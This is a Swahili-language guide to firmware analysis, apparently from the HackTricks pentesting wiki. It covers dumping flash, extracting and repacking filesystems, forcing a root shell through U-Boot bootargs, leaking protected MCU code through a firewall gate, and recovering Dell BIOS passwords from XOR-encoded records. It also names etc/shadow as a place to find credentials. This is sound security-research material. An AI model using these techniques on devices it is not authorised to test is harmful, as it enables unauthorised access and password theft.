# <span class="translation-source-anchor" id="firmware-analysis"></span>Uchambuzi wa Firmware

{{#include ../../banners/hacktricks-training.md}}

Kwa hatua ya kusimbua programu dhibiti katika mnyororo wa ufikiaji wa huduma wa DDS/RTPS, tazama [mgeuko changamani wa Unitree UPK](../../network-services-pentesting/dds-rtps-security.md#compound-pivots-exposed-by-dds-service-access).

## <span class="translation-source-anchor" id="introduction"></span>**Utangulizi**

### <span class="translation-source-anchor" id="related-resources"></span>Nyenzo zinazohusiana

Kwa ajili ya kupata firmware kupitia miingiliano ya maunzi iliyo wazi, angalia [Utupaji wa firmware kwa kutumia koni ya UART](../hardware-hacking/uart.md#dumping-firmware-with-uart-console) na [Utupaji wa SPI flash](../hardware-hacking/spi.md#dumping-firmware-from-eeproms). Kwa ajili ya kunasa data ya UART inayoweza kurudiwa wakati wa kuwasha kabla ya kufikia koni, angalia [Udhibiti wa nishati kupitia SCPI na upataji wa data kwa oscilloscope](../hardware-hacking/uart.md#automating-boot-time-uart-capture-with-scpi).

{{#ref}}
uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

{{#ref}}
synology-encrypted-archive-decryption.md
{{#endref}}

{{#ref}}
../../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md
{{#endref}}

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

{{#ref}}
mediatek-xflash-carbonara-da2-hash-bypass.md
{{#endref}}

Firmware ni programu muhimu inayowezesha vifaa kufanya kazi kwa usahihi kwa kusimamia na kurahisisha mawasiliano kati ya vipengele vya maunzi na programu ambazo watumiaji hutumia. Huhifadhiwa kwenye kumbukumbu ya kudumu, na hivyo kuhakikisha kuwa kifaa kinaweza kufikia maagizo muhimu tangu kinapowashwa, hali inayoanzisha mfumo endeshi. Kuchunguza na ikiwezekana kurekebisha firmware ni hatua muhimu katika kutambua udhaifu wa usalama.<sup>[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="gathering-information"></span>**Kukusanya Taarifa**

**Kukusanya taarifa** ni hatua muhimu ya awali katika kuelewa muundo wa kifaa na teknolojia zinazotumiwa nacho. Mchakato huu unahusisha kukusanya data kuhusu:

- Usanifu wa CPU na mfumo endeshi unaotumia
- Maelezo mahususi ya kipakiaji cha kuwasha
- Mpangilio wa maunzi na hati za data
- Vipimo vya msingi wa msimbo na maeneo ya msimbo chanzi
- Maktaba za nje na aina za leseni
- Historia za masasisho na vyeti vya udhibiti
- Michoro ya usanifu na mtiririko
- Tathmini za usalama na udhaifu uliotambuliwa

Kwa madhumuni haya, zana za **upelelezi wa vyanzo huria (OSINT)** ni muhimu sana, kama ilivyo uchanganuzi wa vipengele vyovyote vya programu huria vinavyopatikana kupitia ukaguzi wa mikono na wa kiotomatiki. Zana kama vile [Coverity Scan](https://scan.coverity.com) na [LGTM ya Semmle](https://lgtm.com/#explore) hutoa uchanganuzi tuli bila malipo unaoweza kutumiwa kutafuta matatizo yanayoweza kutokea.

## <span class="translation-source-anchor" id="acquiring-the-firmware"></span>**Upataji wa Firmware**

Firmware inaweza kupatikana kwa njia mbalimbali, kila moja ikiwa na kiwango chake cha ugumu:

- **Moja kwa moja** kutoka kwa chanzo (watengenezaji, wazalishaji)
- **Kuijenga** kwa kufuata maagizo yaliyotolewa
- **Kupakua** kutoka kwenye tovuti rasmi za usaidizi
- Kutumia hoja za **Google dork** kutafuta faili za programu dhibiti zilizowekwa mtandaoni
- Kufikia **hifadhi ya wingu** moja kwa moja, kwa kutumia zana kama [S3Scanner](https://github.com/sa7mon/S3Scanner)
- Kudukua **masasisho** kwa kutumia mbinu za mtu-katikati
- **Kutoa** kutoka kwenye kifaa kupitia miunganisho kama **UART**, [**JTAG**](../hardware-hacking/jtag.md#halting-the-cpu-and-dumping-memoryflash), au **PICit**
- Kunasa maombi ya **masasisho** ndani ya mawasiliano ya kifaa
- Kutambua na kutumia **miisho ya masasisho iliyowekwa moja kwa moja kwenye msimbo**
- **Kudondoa** kutoka kwenye kipakiaji cha kuwasha au mtandao
- **Kutoa na kusoma** chipu ya hifadhi, kama njia nyingine zote zitashindikana, kwa kutumia zana zinazofaa za maunzi

### <span class="translation-source-anchor" id="uart-only-logs-force-a-root-shell-via-u-boot-env-in-flash"></span>Kumbukumbu za UART pekee: lazimisha ganda la root kupitia mazingira ya U-Boot kwenye flash

Ikiwa UART RX itapuuzwa (kumbukumbu pekee), bado unaweza kulazimisha ganda la init kwa **kuhariri blob ya mazingira ya U-Boot** nje ya mtandao:<sup>[[6]](#references)</sup>

1. Dondoa SPI flash kwa klipu ya SOIC-8 na kifaa cha kupanga programu (3.3V):
   ```bash
   flashrom -p ch341a_spi -r flash.bin
   ```
2. Tafuta kizigeu cha mazingira ya U-Boot, hariri `bootargs` ili kujumuisha `init=/bin/sh`, na **kokotoa upya CRC32 ya mazingira ya U-Boot** kwa blob hiyo.
3. Andika upya kizigeu cha mazingira pekee kisha washa upya; ganda linapaswa kuonekana kwenye UART.

Hii ni muhimu kwenye vifaa vilivyopachikwa ambapo ganda la kipakiaji cha kuwasha limezimwa lakini kizigeu cha mazingira kinaweza kuandikika kupitia ufikiaji wa nje wa flash.

### <span class="translation-source-anchor" id="disclosing-protected-code-through-a-firewall-copy-task"></span>Kufichua msimbo uliolindwa kupitia kazi ya kunakili ya Firewall

Baadhi ya MCU huruhusu msimbo wa programu usiolindwa kuita lango la eneo lililolindwa badala ya kusoma Flash iliyolindwa moja kwa moja. Baada ya kupata uwezo wa kutekeleza msimbo wa programu, kagua kila kazi ya lango kama primitive tofauti ya kuhamisha kumbukumbu. Katika kisa cha Cypherock X1, lango la simu la STM32L4 Firewall lilikubali kazi, kielekezi cha nje cha `data`, urefu, na `address` iliyolindwa. Kazi ya kuandika ilishindwa kukataa kielekezi cha chanzo cha `data` kilichoelekeza ndani ya Firewall Code. Muitaji hakuweza kusoma msimbo huo moja kwa moja, lakini lango lenyewe lingeweza kuunakili kwenye hifadhi isiyobadilika iliyolindwa, ambayo kazi ya kusoma iliyoruhusiwa ingeufichua.<sup>[[15]](#references)</sup>

Ili kurudia aina hii ya ufichuaji, tambua ukurasa wa hifadhi uliolindwa unaoweza kuandikwa na wenye kazi ya kusoma inayolingana, weka chanzo cha kuandika kwenye anwani zinazofuatana za msimbo uliolindwa, kisha soma tena baiti zilizohifadhiwa kwa muda. Kagua kifaa cha hifadhi kabla ya kurudia uandishi: katika kisa hiki kilikuwa Flash, kwa hiyo ukurasa ulihitaji kufutwa kabla ya kutumiwa tena. Watafiti walitumia utaratibu uliofuta na kurejesha maudhui halali ya Secure Data Storage, kisha wakaweka msimbo katika nafasi iliyobaki badala ya kubatilisha data ya pochi. Hili linahitaji utekelezaji wa msimbo kwenye MCU na lango la mwito linaloweza kufikiwa; si njia ya kupita uthibitishaji ili kusoma moja kwa moja kutoka kwa seva pangishi isiyothibitishwa.<sup>[[15]](#references)</sup>

Msimbo uliorejeshwa unaweza kufichua [mapengo ya uaminifu katika masasisho ya programu dhibiti na uadilifu wa mchakato wa kuwasha](firmware-integrity.md#fragmented-update-state-and-writable-integrity-metadata).<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-the-firmware"></span>Kuchanganua programu dhibiti

Sasa kwa kuwa **una programu dhibiti**, unahitaji kutoa maelezo kuihusu ili ujue jinsi ya kuishughulikia. Zana tofauti unazoweza kutumia kwa hilo:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #print offsets in hex
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head # might find signatures in header
fdisk -lu <bin> #lists a drives partition and filesystems if multiple
```

Usipopata mengi kwa kutumia zana hizo, angalia **entropy** ya picha kwa `binwalk -E <bin>`; ikiwa entropy ni ndogo, huenda haijasimbwa kwa njia fiche. Ikiwa entropy ni kubwa, huenda imesimbwa kwa njia fiche (au imebanwa kwa namna fulani).

Zaidi ya hayo, unaweza kutumia zana hizi kutoa **faili zilizopachikwa ndani ya programu dhibiti**:


{{#ref}}
../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/file-data-carving-recovery-tools.md
{{#endref}}

Au tumia [**binvis.io**](https://binvis.io/#/) ([msimbo](https://code.google.com/archive/p/binvis/)) kukagua faili.

### <span class="translation-source-anchor" id="raw-display-assets-in-external-flash"></span>Vipengee ghafi vya kuonyesha katika kumbukumbu ya flash ya nje

Dampo la SPI ya nje si lazima liwe programu dhibiti inayotekelezeka ya MCU. Kwa kifaa lengwa cha Cortex-M, linganisha mwanzo wa kila eneo linaloweza kuwa na msimbo na ramani ya kumbukumbu ya kifaa: jedwali la kawaida la vekta huanza na kielekezi cha rafu cha SRAM kinachowezekana na anwani ya kidhibiti cha uwekaji upya katika kumbukumbu inayotekelezeka. Kutokuwepo kwa jedwali la vekta kwenye nafasi ya mwanzo pekee hakuthibitishi kwamba chipu nzima haina msimbo; kagua nafasi nyingine na mpangilio wa kuwasha. Ikiwa `binwalk` haipati kontena, kagua baiti ghafi na ulinganishe anwani za usomaji wa flash kutoka kwa [kirekodi cha SPI kilichosimbuliwa](../hardware-hacking/spi.md#reconstructing-spi-flash-reads-with-a-logic-analyzer) na vitendo vinavyopakia skrini mpya.<sup>[[14]](#references)</sup>

Kwa eneo la vipengee vya kuonyesha, jaribu miundo na vipimo tofauti vya pikseli badala ya kudhani ni PNG/JPEG. Kifaa kilichonukuliwa kilitumia fremu za **80×160 RGB565 za mpangilio mdogo wa baiti** : kwa baiti mbili kwa kila pikseli, fremu ina **baiti 25,600** (KiB 25), si kilobiti 24. Anwani ya usomaji wa flash iliyosimbuliwa ilitambua nafasi ya kipengee cha skrini; mtafiti alibadilisha picha iliyotayarishwa kwa kutumia `ffmpeg -i bubo.jpg -pix_fmt rgb565le test.rgb`, akabadilisha kipengee cha ukubwa sawa kwenye dampo asili, akakiandika kwa kutumia `flashrom -p linux_spi:dev=/dev/spidev0.0 -w flashme.bin`, na kuthibitisha picha mpya kwenye skrini. Hili linaonyesha *vipengee vya kuonyesha vinavyoweza kuandikwa kwenye kumbukumbu ya nje*, si utoaji au uandikaji upya wa programu dhibiti ya ndani ya MCU. Hifadhi dampo asili na uthibitishe vipimo, mpangilio wa baiti, nafasi na urefu wa kibadala kabla ya kuandika chochote.<sup>[[14]](#references)</sup>

### <span class="translation-source-anchor" id="differential-flash-analysis-and-recoverable-xor-secret-stores"></span>Uchanganuzi linganishi wa flash na hifadhi za siri za XOR zinazoweza kurejeshwa

Wakati mpangilio wa programu dhibiti hauna muundo wa hifadhi uliorekodiwa, kwanza fanya usomaji kadhaa wa flash unaolingana, badilisha **mpangilio mmoja tu** , tupa chipu nzima tena, kisha linganisha nafasi. Kurudia jaribio kwa kutumia thamani zilizodhibitiwa hutofautisha mpangilio huo na vihesabio pamoja na metadata ya uandishi; mabadiliko kwenye nafasi mpya badala ya mahali pale pale huashiria hifadhi ya kuongeza data pekee au iliyopangwa kama logi. Hifadhi maingizo yaliyofutwa/yaliyowekewa alama ya kufutwa, kwa kuwa baiti za data zake zinaweza bado kurejeshwa.<sup>[[12]](#references)[[13]](#references)</sup>

```bash
sha256sum baseline-1.bin baseline-2.bin baseline-3.bin
cmp -l baseline-1.bin changed.bin
```

Baada ya kupata eneo, toa moduli za programu dhibiti kwa kutumia zana kama vile `binwalk`, kisha fanya uhandisi wa kinyume wa sehemu ya kuandika/kuthibitisha katika Ghidra. Thibitisha mipaka ya sehemu, ujazaji, uorodheshaji wa funguo na utoaji wa funguo kwenye msimbo badala ya kukisia utaratibu kwa kutegemea tu mifumo ya maandishi fiche.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-keys-from-encrypted-zero-padding"></span>Rejesha funguo kutoka kwa ujazaji sifuri uliosimbwa kwa njia fiche

Kama ilivyoelezwa kwenye [usimbaji fiche unaotumia XOR](../../crypto/symmetric/#xor-based-encryption), maandishi wazi yanayojulikana hufichua baiti za mkondo wa ufunguo katika nafasi zilezile. Sehemu yenye ukubwa usiobadilika huwa katika hatari zaidi hasa pale ambapo ujazo wake wa sifuri unajumuisha kila faharasa ya ufunguo wa XOR unaojirudia: ujazo huo uliosimbwa hufichua baiti hizo za ufunguo moja kwa moja kwa sababu `0x00 XOR key_byte = key_byte`. Ikiwa kila faharasa ya ufunguo imejumuishwa, tengeneza upya ufunguo kutoka mwisho wa maandishi yaliyosimbwa na usimbue baiti zenye data.<sup>[[12]](#references)</sup>

Umbizo la nenosiri la BIOS la DVAR la Dell lenye udhaifu ni mfano halisi: baiti `0` ya sehemu yenye baiti 32 iko katika maandishi wazi, ilhali baiti `1..31` hutumia ufunguo unaojirudia wa baiti 20.<sup>[[12]](#references)</sup>

```text
stored[0] = password[0]
stored[i] = password[i] XOR key[(i - 1) mod 20]  # i = 1..31
```

Kwa nenosiri lenye urefu wa `L`, nafasi `L..31` zilikuwa sifuri kabla ya XOR. Wakati `L <= 12`, nafasi hizo hujumuisha kila faharasa ya ufunguo, hivyo ufunguo kamili na nenosiri hurejeshwa bila kutumia mbinu ya kujaribu uwezekano wote:<sup>[[12]](#references)</sup>

```text
key[(i - 1) mod 20] = stored[i]                  # padding positions
password[i] = stored[i] XOR key[(i - 1) mod 20] # populated positions
```

#### <span class="translation-source-anchor" id="lift-keys-from-historical-records"></span>Pata funguo kutoka kwenye rekodi za kihistoria

Usichanganue kila rekodi kivyake. Ufunguo wa DVAR hutokana takribani na `modified_md5(device_seed || variable_GUID || password[0])`: mbegu ya kifaa na GUID hazibadiliki, na ingizo pekee linalotegemea nenosiri ni baiti ya kwanza iliyo wazi. Hii hutoa funguo zisizozidi 256 kwa kila kifaa na kufanya rekodi zinazoanza kwa baiti ileile zitumie ufunguo mmoja. Panga rekodi zinazotumika na zilizofutwa kulingana na baiti hiyo; rekodi fupi ya kihistoria inaweza kufichua ufunguo kamili kupitia ujazo na kusimbua rekodi ndefu ya sasa ambayo ujazo wake wenyewe hautoshi. Kwa hiyo, kubadilisha nenosiri kunaweza kuongeza hatari wakati maandishi ya zamani yaliyosimbwa yanawekewa alama ya kufutwa badala ya kufutwa kabisa.<sup>[[12]](#references)</sup>

Zana ya [`dellpwn`](https://github.com/R3n5k1/dellpwn) hutafuta DVAR, huthibitisha rekodi zinazoweza kuwa sahihi, hurejesha nywila, na inaweza kuonyesha baiti ghafi zilizohifadhiwa/za ufunguo. Itengeneze kutoka kwenye nakala iliyokaguliwa ya hazina ya msimbo, kisha changanua picha ya flash iliyothibitishwa kama ifuatavyo:<sup>[[13]](#references)</sup>

```bash
cargo install --path .
dellpwn scan dump.bin --raw
dellpwn scan dump.bin --partial  # include uncertain recoveries
```

Kwa vichanganuzi maalum, kataa matokeo chanya ya uongo kwa kuangalia muundo wa rekodi, masharti ya herufi zinazoweza kuchapishwa, ukaguzi wa ujazo wa sufuri, entropia ya ufunguo na uthabiti pale ufunguo unapojirudia. Ikiwa nakala rudufu zinazojirudia zinaonyesha mabadiliko machache ya biti kwa kila uandishi, orodhesha barakoa zilizoonekana na panga marekebisho kulingana na masharti haya, lakini ripoti herufi zisizo na uhakika badala ya kuwasilisha matokeo ya kihisia kana kwamba ni urejeshaji sahihi kabisa.<sup>[[12]](#references)</sup>

Vithibitishaji vya nenosiri vinapaswa kuhifadhi heshi ya njia moja yenye chumvi na inayorudiwa mara nyingi, badala ya maandishi yaliyosimbwa yanayoweza kurejeshwa; na mifumo ya hifadhi inayopanga kumbukumbu inapaswa kuondoa kwa usalama nyenzo za siri zilizopitwa na wakati.<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="getting-the-filesystem"></span>Kupata Mfumo wa Faili

Kwa kutumia zana zilizotajwa hapo awali, zenye maoni kama `binwalk -ev <bin>`, unapaswa kuwa umeweza **kutoa mfumo wa faili**.\
Kwa kawaida Binwalk huitoa ndani ya **folda yenye jina la aina ya mfumo wa faili**, ambayo mara nyingi huwa mojawapo ya hizi: squashfs, ubifs, romfs, rootfs, jffs2, yaffs2, cramfs, initramfs.

#### <span class="translation-source-anchor" id="manual-filesystem-extraction"></span>Utoaji wa Mfumo wa Faili kwa Mkono

Wakati mwingine, binwalk **haitakuwa na baiti ya alama ya mfumo wa faili kwenye sahihi zake**. Katika hali hizi, tumia binwalk **kutafuta nafasi ya mfumo wa faili na kukata mfumo wa faili uliobanwa** kutoka kwenye faili jozi, kisha **utoe kwa mkono** mfumo wa faili kulingana na aina yake kwa kutumia hatua zilizo hapa chini.

```
$ binwalk DIR850L_REVB.bin

DECIMAL HEXADECIMAL DESCRIPTION
----------------------------------------------------------------------------- ---

0 0x0 DLOB firmware header, boot partition: """"dev=/dev/mtdblock/1""""
10380 0x288C LZMA compressed data, properties: 0x5D, dictionary size: 8388608 bytes, uncompressed size: 5213748 bytes
1704052 0x1A0074 PackImg section delimiter tag, little endian size: 32256 bytes; big endian size: 8257536 bytes
1704084 0x1A0094 Squashfs filesystem, little endian, version 4.0, compression:lzma, size: 8256900 bytes, 2688 inodes, blocksize: 131072 bytes, created: 2016-07-12 02:28:41
```

Tekeleza **amri ya dd** ifuatayo ili kukata mfumo wa faili wa Squashfs.

```
$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs

8257536+0 records in

8257536+0 records out

8257536 bytes (8.3 MB, 7.9 MiB) copied, 12.5777 s, 657 kB/s
```

Vinginevyo, unaweza pia kutekeleza amri ifuatayo.

`$ dd if=DIR850L_REVB.bin bs=1 skip=$((0x1A0094)) of=dir.squashfs`

- Kwa squashfs (iliyotumika katika mfano hapo juu)

`$ unsquashfs dir.squashfs`

Baadaye, faili zitakuwa kwenye saraka ya "`squashfs-root`".

- Faili za kumbukumbu ya CPIO

`$ cpio -ivd --no-absolute-filenames -F <bin>`

- Kwa mifumo ya faili ya jffs2

`$ jefferson rootfsfile.jffs2`

- Kwa mifumo ya faili ya ubifs inayotumia NAND flash

`$ ubireader_extract_images -u UBI -s <start_offset> <bin>`

`$ ubidump.py <bin>`

### <span class="translation-source-anchor" id="repacking-a-squashfs-rootfs-inside-a-raw-flash-image"></span>Kupakia upya mfumo wa faili wa msingi wa SquashFS ndani ya picha ghafi ya flash

Ili kurekebisha mfumo wa faili wa msingi wa SquashFS katika dump ghafi ya flash, pata mwanzo na urefu wa kizigeu kutoka kwenye jedwali la vigawanyo la kifaa lengwa, kisha tenga eneo hilo pekee. Katika dump iliyorekodiwa ya Contra Pocket Player ya MiB 128, mfumo wa faili wa msingi huanzia LBA 32768 na huchukua sekta 133120 za baiti 512 (MiB 65). Ujenge upya kwa kutumia mbano wa awali wa gzip na ukubwa wa bloku wa baiti 131072. Hakikisha matokeo yanatoshea kwenye kizigeu kabla ya kuyaandika kwenye nakala ya dump nzima. Uandishi wa mwisho wa RockUSB hutegemea kifaa; mtiririko huu wa kazi haupuuzi ukaguzi wa sahihi ya programu dhibiti kwenye vifaa vingine.<sup>[[20]](#references)</sup>

```bash
dd if=nand_dump.bin of=rootfs.squashfs bs=512 skip=32768 count=133120
unsquashfs -d rootfs/ rootfs.squashfs
# Edit the extracted rootfs, then rebuild it.
mksquashfs rootfs/ rootfs_new.squashfs -comp gzip -b 131072 -noappend -no-xattrs
test "$(stat -c%s rootfs_new.squashfs)" -le 68157440 || exit 1
cp nand_dump.bin nand_modded.bin
dd if=rootfs_new.squashfs of=nand_modded.bin bs=512 seek=32768 conv=notrunc
sudo rkflashtool w 0 262144 < nand_modded.bin
```

Tumia mfumo wa faili unaotofautisha herufi kubwa na ndogo kwa uchimbuaji na upakiaji upya. Mfumo huu wa faili wa msingi una viungo vya kiishara vya `libMali.so` na `libmali.so`. Kwenye hifadhi ya macOS isiyotofautisha herufi kubwa na ndogo, `unsquashfs` haiwezi kuunda vyote viwili; kiungo kinachokosekana kinaweza kuzuia RetroArch kuanzishwa baada ya kuwasha upya kwa kuandika picha. Hakikisha viungo vyote viwili vimenusurika uchimbuaji kabla ya kujenga upya picha.<sup>[[20]](#references)</sup>

Kwa maelezo ya kutafsiri jedwali la vigawanyo, tazama [GPT](../../generic-methodologies-and-resources/basic-forensic-methodology/partitions-file-systems-carving/#gpt-guid-partition-table). Kwa muktadha wa uthibitishaji wa sahihi, tazama [Uadilifu wa Programu Dhibiti](firmware-integrity.md).

### <span class="translation-source-anchor" id="reconstructing-split-embedded-root-filesystems"></span>Kuunda upya mifumo ya faili ya root iliyopachikwa iliyogawanywa

Ikiwa nakala ghafi ya eMMC/SSD ina kichwa halali cha mfumo wa faili lakini nafasi za metadata zake zinafika nje ya sehemu ya diski inayotarajiwa, usiihitimishe mara moja kuwa imeharibika. Msimbo wa kuwasha uliopachikwa unaweza kuunda kifaa halisi cha root kutoka kwa masafa mengi halisi kwa kutumia Device Mapper, kwa hiyo kuchonga sehemu moja ya GPT hutoa tu kipande cha kwanza.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="triage-the-complete-media-image"></span>Panga kipaumbele cha ukaguzi wa picha kamili ya hifadhi

Kwanza hakikisha kuwa upataji umekamilika, ukubwa umetulia, na hakuna programu ya kuandika ambayo bado imefungua picha. Ikiwa jina la faili linaweka anwani ya mwanzo/mwisho, linganisha masafa hayo na idadi halisi ya baiti. Rejesha GPT katika hali ya kusoma pekee na uambatishe masafa yanayohitajika tu; **us** iendeshe `vgchange -ay` dhidi ya volume halisi isiyoaminika kwenye kituo cha kazi, kwa sababu migongano ya vikundi vya volume na uandikaji usiokusudiwa unaweza kutokea.<sup>[[9]](#references)</sup>

```bash
stat -c '%s bytes' firmware.bin
lsof -- firmware.bin
fdisk -l firmware.bin
parted firmware.bin unit B print

# Inspect one partition without copying it
sudo losetup --find --show --read-only \
  --offset "$PART_OFF" --sizelimit "$PART_LEN" firmware.bin
```

Pendelea VM ya muda mfupi ikiwa mantiki asilia ya uanzishaji au mrundikano wa LVM unahitaji kuona picha nzima. Kumbukumbu za kihistoria za uanzishaji kutoka kwenye sehemu ya kawaida ya uanzishaji zina manufaa hasa: kipakiaji cha uanzishaji huenda kilirekodi nafasi za kontena maalumu, urefu wa vipengele, uteuzi wa nafasi, kanuni za ulinganifu, na uthibitishaji wa sahihi. Tumia thamani hizo kuchonga mstari wa amri/kernel/initramfs iliyopachikwa, kisha uthibitishe kila matokeo kivyake kwa `file`, baiti za magic, na `binwalk`; kusoma hadi mwisho wa kontena kunaweza kuongeza kimakosa initrd, kipengee cha ACPI, au sahihi kwenye kernel.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="recover-the-boot-time-block-map"></span>Rejesha ramani ya bloku ya wakati wa uanzishaji

Toa initramfs ya kernel na uchanganue kwa uhandisi wa kinyume `/init` yake pamoja na maktaba zozote za hifadhi. Katika [Reversing Tools & Basic Methods](../../reversing/reversing-tools-basic-methods/), fuata marejeleo ya mifuatano ya `/proc/cmdline`, `/dev/mapper/`, `dmsetup`, `BLKGETSIZE64`, na njia za sehemu; kisha fuatilia msimbo unaochagua nafasi amilifu ya A/B na kuunda jedwali. Sehemu nzuri za kuanzia katika radare2 ni `r2 -A init`, `afl`, `pdf @ main`, na `pdf @ fcn.xxxxx`.<sup>[[9]](#references)</sup>

Lengo la linear huweka masafa mfululizo ya kifaa dhahania juu ya masafa ya kifaa kimoja au zaidi vinavyounga mkono. Jedwali lililorejeshwa lenye sehemu mbili mara nyingi huwa na muundo huu (nafasi na urefu wote ni sekta za baiti 512):<sup>[[9]](#references)[[10]](#references)</sup>

```text
0              <seg1_sectors> linear /dev/mmcblk0p2 0
<seg1_sectors> <seg2_sectors> linear /dev/mmcblk0p4 <tail_start>
```

Zalisha upya hesabu za msimbo wa mashine kwa usahihi, ikijumuisha upana wa namba kamili, uhamishaji wa biti, na ubadilishaji wa vipimo. Kwa mfano, usemi ufuatao huzungusha ukubwa wa baiti kwenda chini hadi kwenye mpaka wa 4-KiB na ndipo huubadilisha kuwa sekta za baiti 512; kuubadilisha na `p4_bytes // 512` huhamisha sehemu ya mwisho iliyochaguliwa kwa `p4_bytes % 4096` kila mara sehemu hiyo haijalinganishwa na ukurasa.<sup>[[9]](#references)</sup>

```python
p4_sectors = (p4_bytes >> 12) << 3
effective_bytes = p4_sectors * 512
tail_start = effective_bytes - tail_distance
```

Jenga upya picha bapa ya uchanganuzi kwa kunakili masafa kwa mpangilio wa jedwali, kwa kutumia vipande vyenye ukubwa wenye kikomo badala ya kupakia nakala nzima ya hifadhi kwenye kumbukumbu. Hii pia huepusha kuunda vifaa vya mapper kwenye mfumo mwenyeji. Weka nafasi zilizotokana na GPT, hesabu za sekta zilizogeuzwa, na urefu wa matokeo tofauti kama masharti ya uthibitishaji.<sup>[[9]](#references)</sup>

#### <span class="translation-source-anchor" id="distinguish-corruption-from-a-constant-reconstruction-error"></span>Tofautisha uharibifu na hitilafu ya mara kwa mara ya uundaji upya

Kwa SquashFS, angalia magic ya `hsqs` na usome uga wa baiti 64 wa little-endian `bytes_used` kwenye nafasi ya 40 ya superblock kabla ya kuendesha `unsquashfs`. Ikiwa utoaji utashindwa katika miundo kadhaa isiyohusiana, tafuta eneo pana karibu na nafasi zinazotarajiwa na uhakikishe kuwa watahiniwa wana miundo thabiti: bloku ya metadata inayoweza kufunguliwa kwa mgandamizo, maingizo kadhaa halali ya saraka yanayofuatana, uga wa inode unaoeleweka, inode ya root inayolingana na idadi ya inode, au muundo halali wa metadata ya uadilifu. Ulinganifu mmoja wa kihesabu uliosainiwa hautoshi.<sup>[[9]](#references)</sup>

```python
import struct

with open("rootfs.img", "rb") as f:
    sb = f.read(96)
assert sb[:4] == b"hsqs"
bytes_used = struct.unpack_from("<Q", sb, 40)[0]
nominal_end = (bytes_used + 4095) & ~4095
print(hex(bytes_used), hex(nominal_end))
```

Wakati tofauti ileile iliyosainiwa inapofanya miundo huru iwe halali—kwa mfano, metadata ya saraka na rekodi ya verity—chanzo kinachowezekana zaidi ni hitilafu ya kimfumo ya mwanzo wa sehemu, badala ya baiti zilizokosekana. Rudia hesabu iliyogeuzwa na utafute mabaki yaliyotupwa, signedness, kufurika kwa nambari au kuzungusha sekta/ukurasa kabla ya kujaribu kurejesha faili yatima au kurekebisha metadata ya mfumo wa faili.<sup>[[9]](#references)</sup>

Hatimaye, weka mipaka ya ulinzi kando: ujazo wa LUKS uliofungwa kwa TPM hulinda usiri wa data, ilhali ulinganishaji wa dm-verity uliosainiwa hulinda uadilifu wa mfumo wa faili wa msingi. TPM ya programu haiwezi kurejesha ufunguo uliofungwa kwa TPM halisi ya awali, na kuwasha SquashFS iliyorekebishwa kupitia init ya utafiti pekee ambayo haifanyi uthibitishaji wa verity hakughushi sahihi yake wala kuvunja dm-verity.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="analyzing-firmware"></span>Kuchanganua Firmware

Baada ya kupata firmware, ni muhimu kuichunguza kwa kina ili kuelewa muundo wake na uwezekano wa udhaifu. Mchakato huu unahusisha kutumia zana mbalimbali kuchanganua na kutoa data muhimu kutoka kwenye picha ya firmware.

### <span class="translation-source-anchor" id="initial-analysis-tools"></span>Zana za Uchambuzi wa Awali

Kwa zana na maandishi zaidi kuhusu uchanganuzi wa firmware, angalia [sehemu ya firmware katika Zana na Rasilimali za Watu Wengine](../../generic-methodologies-and-resources/third-party-tools-and-resources.md#firmware).

Seti ya amri imetolewa kwa ukaguzi wa awali wa faili ya jozi (inayorejelewa kama `<bin>`). Amri hizi husaidia kutambua aina za faili, kutoa mifuatano ya maandishi, kuchanganua data ya jozi na kuelewa maelezo ya sehemu na mfumo wa faili:

```bash
file <bin>
strings -n8 <bin>
strings -tx <bin> #prints offsets in hexadecimal
hexdump -C -n 512 <bin> > hexdump.out
hexdump -C <bin> | head #useful for finding signatures in the header
fdisk -lu <bin> #lists partitions and filesystems, if there are multiple
```

Ili kutathmini hali ya usimbaji fiche ya picha, hukagua **entropy** kwa kutumia `binwalk -E <bin>`. Entropy ya chini hudokeza kutokuwepo kwa usimbaji fiche, ilhali entropy ya juu huashiria uwezekano wa usimbaji fiche au ukandamizaji.

Kwa ajili ya kutoa **faili zilizopachikwa**, inapendekezwa kutumia zana na rasilimali kama vile nyaraka za **file-data-carving-recovery-tools** na **binvis.io** kwa ukaguzi wa faili.

### <span class="translation-source-anchor" id="extracting-the-filesystem"></span>Kutoa Mfumo wa Faili

Kwa kutumia `binwalk -ev <bin>`, kwa kawaida mtu anaweza kutoa mfumo wa faili, mara nyingi kwenye saraka iliyopewa jina la aina ya mfumo wa faili (kwa mfano, squashfs, ubifs). Hata hivyo, **binwalk** inaposhindwa kutambua aina ya mfumo wa faili kwa sababu baiti za alama hazipo, ni lazima kuutoa mwenyewe. Hii inahusisha kutumia `binwalk` kutafuta nafasi ya kuanzia ya mfumo wa faili, kisha kutumia amri ya `dd` kukata na kutoa mfumo wa faili:

```bash
$ binwalk DIR850L_REVB.bin

$ dd if=DIR850L_REVB.bin bs=1 skip=1704084 of=dir.squashfs
```

Baadaye, kulingana na aina ya mfumo wa faili (kwa mfano, squashfs, cpio, jffs2, ubifs), hutumika amri tofauti ili kutoa yaliyomo kwa mikono.

### <span class="translation-source-anchor" id="filesystem-analysis"></span>Uchambuzi wa Mfumo wa Faili

Baada ya kutoa mfumo wa faili, huanza kutafuta dosari za usalama. Huchunguza daemon za mtandao zisizo salama, vitambulisho vilivyowekwa moja kwa moja kwenye msimbo, vituo vya API, utendaji wa seva za masasisho, msimbo ambao haujakompailiwa, hati za uanzishaji na jozi zilizokompailiwa kwa uchanganuzi wa nje ya mtandao.

**Maeneo muhimu** na **vipengee** vya kukagua ni pamoja na:

- **etc/shadow** na **etc/passwd** kwa ajili ya vitambulisho vya watumiaji
- Vyeti na funguo za SSL katika **etc/ssl**
- Faili za usanidi na hati zinazoweza kuwa na udhaifu
